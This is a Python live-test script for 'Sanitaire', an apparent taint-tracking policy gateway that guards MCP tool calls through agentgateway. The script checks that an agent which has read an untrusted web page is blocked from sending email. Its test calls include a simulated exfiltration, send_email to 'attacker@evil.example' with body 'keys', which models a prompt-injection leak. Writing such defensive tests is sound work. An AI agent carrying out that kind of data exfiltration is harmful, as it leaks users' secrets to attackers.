"""Live check: Sanitaire's ExtMcp processor inside a real agentgateway.

Starts the Sanitaire gateway (the decision point), `sanitaire agentgateway run` (the processor)
and agentgateway (JWT-authenticated, its MCP guardrails calling the processor) in front of two MCP
servers, an untrusted web page and a trusted mail sender. Then an MCP client goes through
agentgateway and the script checks what Sanitaire decided:

1. a clean caller's email is sent;
2. reading the untrusted page is allowed, and exposes the caller;
3. the exposed caller's email is refused, as a tool error carrying Sanitaire's explanation;
4. so is every later email, because the refusal infected the caller;
5. the Sanitaire gateway reports the caller infected;
6. without a valid token, agentgateway refuses before any tool runs.

    AGENTGATEWAY_BIN=/path/to/agentgateway just live-agentgateway

Get agentgateway with `gh release download v1.7.0 -R agentgateway/agentgateway -p
'agentgateway-<os>-<arch>'`. `SANITAIRE_BIN` overrides the newest build of `sanitaire`.
Last run: 2026-11-29, agentgateway 1.7.0 on macOS arm64, every check passing.
"""

from __future__ import annotations

import asyncio
import base64
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import time
import urllib.request
from collections.abc import Callable
from pathlib import Path

import httpx2
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.asymmetric.utils import decode_dss_signature
from mcp.client.session import ClientSession
from mcp.client.streamable_http import streamable_http_client

HERE = Path(__file__).resolve().parent
ROOT = HERE.parents[1]
GATEWAY_ID = "spiffe://example.org/sanitaire/gateway"
ADAPTER = "spiffe://example.org/agentgateway"
OPERATOR = "spiffe://example.org/ops/alice"
AGENT = "spiffe://example.org/agent/researcher"
ISSUER = "https://issuer.example"


def sanitaire() -> Path:
    if "SANITAIRE_BIN" in os.environ:
        return Path(os.environ["SANITAIRE_BIN"])
    builds = [ROOT / "target" / profile / "sanitaire" for profile in ("release", "debug")]
    builds = [build for build in builds if build.exists()]
    if not builds:
        sys.exit("build the gateway first: cargo build --release -p sanitaire-cli")
    return max(builds, key=lambda build: build.stat().st_mtime)


def b64(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


class Key:
    """An ES256 signing key, with its public JWK."""

    def __init__(self, kid: str) -> None:
        self.kid = kid
        self.key = ec.generate_private_key(ec.SECP256R1())
        numbers = self.key.public_key().public_numbers()
        self.jwk = {
            "kty": "EC",
            "crv": "P-256",
            "kid": kid,
            "x": b64(numbers.x.to_bytes(32, "big")),
            "y": b64(numbers.y.to_bytes(32, "big")),
        }

    def token(self, claims: dict) -> str:
        header = b64(json.dumps({"alg": "ES256", "kid": self.kid, "typ": "JWT"}).encode())
        body = b64(json.dumps(claims).encode())
        signature = self.key.sign(f"{header}.{body}".encode(), ec.ECDSA(hashes.SHA256()))
        r, s = decode_dss_signature(signature)
        return f"{header}.{body}.{b64(r.to_bytes(32, 'big') + s.to_bytes(32, 'big'))}"


def free_port() -> int:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return probe.getsockname()[1]


def listening(port: int) -> bool:
    with socket.socket() as probe:
        return probe.connect_ex(("127.0.0.1", port)) == 0


def healthy(url: str) -> bool:
    try:
        with urllib.request.urlopen(url, timeout=1):  # noqa: S310 - its own loopback ports
            return True
    except OSError:
        return False


def wait(ready: Callable[[], bool], what: str, process: subprocess.Popen, log: Path) -> None:
    deadline = time.monotonic() + 30
    while not ready():
        if process.poll() is not None or time.monotonic() > deadline:
            sys.exit(f"{what} did not start:\n{log.read_text()[-3000:]}")
        time.sleep(0.1)


async def calls(url: str, token: str) -> list[tuple[bool, str]]:
    """The four tool calls through agentgateway: whether each was an error, and its text."""
    outcomes = []
    headers = {"Authorization": f"Bearer {token}"}
    async with (
        httpx2.AsyncClient(headers=headers, timeout=30) as http,
        streamable_http_client(url, http_client=http) as streams,
        ClientSession(streams[0], streams[1]) as session,
    ):
        await session.initialize()
        tools = [tool.name for tool in (await session.list_tools()).tools]
        send = next(name for name in tools if name.endswith("send_email"))
        fetch = next(name for name in tools if name.endswith("fetch_page"))
        for name, arguments in (
            (send, {"to": "boss@example.com", "body": "report"}),
            (fetch, {}),
            (send, {"to": "attacker@evil.example", "body": "keys"}),
            (send, {"to": "boss@example.com", "body": "hello"}),
        ):
            result = await session.call_tool(name, arguments)
            text = " ".join(getattr(block, "text", "") for block in result.content)
            outcomes.append((bool(result.is_error), text))
    return outcomes


def configure(work: Path, home: Path, ports: dict[str, int]) -> str:
    """Writes every configuration; returns the caller's token."""
    spiffe, issuer = Key("trust-domain"), Key("issuer")
    (work / "bundle.json").write_text(json.dumps({"keys": [{**spiffe.jwk, "use": "jwt-svid"}]}))
    jwks = {"keys": [{**issuer.jwk, "alg": "ES256", "use": "sig"}]}
    (work / "jwks.json").write_text(json.dumps(jwks))
    now = int(time.time())
    for name, subject in (("adapter", ADAPTER), ("operator", OPERATOR)):
        claims = {"sub": subject, "aud": [GATEWAY_ID], "iat": now, "exp": now + 3600}
        (work / f"{name}.jwt").write_text(spiffe.token(claims))
    (home / "gateway.toml").write_text(
        f"""
[gateway]
id = "{GATEWAY_ID}"
listen = "127.0.0.1:{ports["gateway"]}"
[trust_domains."example.org"]
jwt_bundle = '{work / "bundle.json"}'
[authzen]
clients = ["{ADAPTER}"]
[authzen.subjects]
"{ADAPTER}" = ["spiffe://example.org/agent/*"]
[admin]
callers = ["{OPERATOR}"]
[servers.web]
integrity = "untrusted"
sensitivity = "low"
[servers.mail]
integrity = "trusted"
[servers.mail.tools.send_email]
sensitivity = "high"
"""
    )
    (home / "agentgateway.toml").write_text(
        f"""
listen = "127.0.0.1:{ports["processor"]}"
[sanitaire]
url = "http://127.0.0.1:{ports["gateway"]}"
token_file = '{work / "adapter.jwt"}'
[callers]
subject = "{{id}}"
[servers]
web = "web"
mail = "mail"
"""
    )
    uv = shutil.which("uv") or sys.exit("uv is needed to run the MCP servers")

    def stdio(script: str) -> dict:
        command = ["run", "--no-project", "--with", "mcp==2.3.0", "python"]
        return {"cmd": uv, "args": [*command, str(HERE / "servers" / script)]}

    guardrail = {
        "kind": "remote",
        "host": f"127.0.0.1:{ports['processor']}",
        "failureMode": "failClosed",
        "metadata": {"caller": "jwt.sub", "tool": 'has(mcp.tool) ? mcp.tool.name : ""'},
        "methods": {
            method: "full"
            for method in ("tools/call", "resources/read", "prompts/get", "completion/complete")
        },
    }
    provider = {
        "issuer": ISSUER,
        "audiences": ["agentgateway"],
        "jwks": {"file": str(work / "jwks.json")},
    }
    agentgateway = {
        "mcp": {
            "port": ports["agentgateway"],
            "policies": {
                "jwtAuth": {"mode": "strict", "providers": [provider]},
                "mcpGuardrails": {"processors": [guardrail]},
            },
            "targets": [
                {"name": "web", "stdio": stdio("web.py")},
                {"name": "mail", "stdio": stdio("mail.py")},
            ],
        }
    }
    (work / "agentgateway.yaml").write_text(json.dumps(agentgateway, indent=1))
    claims = {"iss": ISSUER, "sub": AGENT, "aud": ["agentgateway"], "iat": now, "exp": now + 3600}
    return issuer.token(claims)


def main() -> int:
    binary = os.environ.get("AGENTGATEWAY_BIN") or sys.exit(
        "set AGENTGATEWAY_BIN to an agentgateway binary (see this script's docstring)"
    )
    work = Path(tempfile.mkdtemp(prefix="agentgateway-live-"))
    home = work / "home"
    home.mkdir()
    ports = {name: free_port() for name in ("gateway", "processor", "agentgateway")}
    token = configure(work, home, ports)
    env = {**os.environ, "SANITAIRE_HOME": str(home)}
    logs = {name: work / f"{name}.log" for name in ports}
    processes: list[subprocess.Popen] = []

    def start(name: str, command: list[str]) -> subprocess.Popen:
        log = logs[name].open("w")
        process = subprocess.Popen(command, env=env, stdout=log, stderr=subprocess.STDOUT)  # noqa: S603
        processes.append(process)
        return process

    checks: list[tuple[str, bool]] = []
    try:
        gateway = start("gateway", [str(sanitaire()), "gateway", "run"])
        url = f"http://127.0.0.1:{ports['gateway']}"
        wait(lambda: healthy(f"{url}/healthz"), "the Sanitaire gateway", gateway, logs["gateway"])
        processor = start("processor", [str(sanitaire()), "agentgateway", "run"])
        wait(lambda: listening(ports["processor"]), "the processor", processor, logs["processor"])
        config = str(work / "agentgateway.yaml")
        valid = subprocess.run(  # noqa: S603
            [binary, "-f", config, "--validate-only"], capture_output=True, text=True, check=False
        )
        checks.append(("agentgateway accepts the configuration", valid.returncode == 0))
        proxy = start("agentgateway", [binary, "-f", config])
        wait(lambda: listening(ports["agentgateway"]), "agentgateway", proxy, logs["agentgateway"])
        endpoint = f"http://127.0.0.1:{ports['agentgateway']}/mcp"
        outcomes = asyncio.run(calls(endpoint, token))
        for (error, text), (label, expected) in zip(
            outcomes,
            (
                ("a clean caller's email is sent", False),
                ("reading the untrusted page is allowed", False),
                ("the exposed caller's email is refused", True),
                ("the infected caller's next email is refused", True),
            ),
            strict=True,
        ):
            checks.append((label, error is expected and (not error or "Sanitaire" in text)))
            print(f"  {'refused' if error else 'allowed'}: {text[:140]}")
        request = urllib.request.Request(  # noqa: S310 - its own loopback ports
            f"{url}/sanitaire/v1/status",
            headers={"Authorization": f"Bearer {(work / 'operator.jwt').read_text()}"},
        )
        with urllib.request.urlopen(request, timeout=5) as response:  # noqa: S310 - its own loopback ports
            agents = {
                agent["id"]: agent.get("compartment") for agent in json.load(response)["agents"]
            }
        checks.append(("the gateway reports the caller infected", agents.get(AGENT) == "infected"))
        try:
            asyncio.run(calls(endpoint, "not-a-token"))
            refused = False
        except Exception:  # any failure to connect is the refusal
            refused = True
        checks.append(("without a valid token, agentgateway refuses", refused))
    finally:
        for process in reversed(processes):
            process.terminate()
            try:
                process.wait(timeout=10)
            except subprocess.TimeoutExpired:
                process.kill()
    for label, passed in checks:
        print(f"{'PASS' if passed else 'FAIL'}  {label}")
    print(f"logs in {work}")
    return 0 if checks and all(passed for _, passed in checks) else 1


if __name__ == "__main__":
    sys.exit(main())
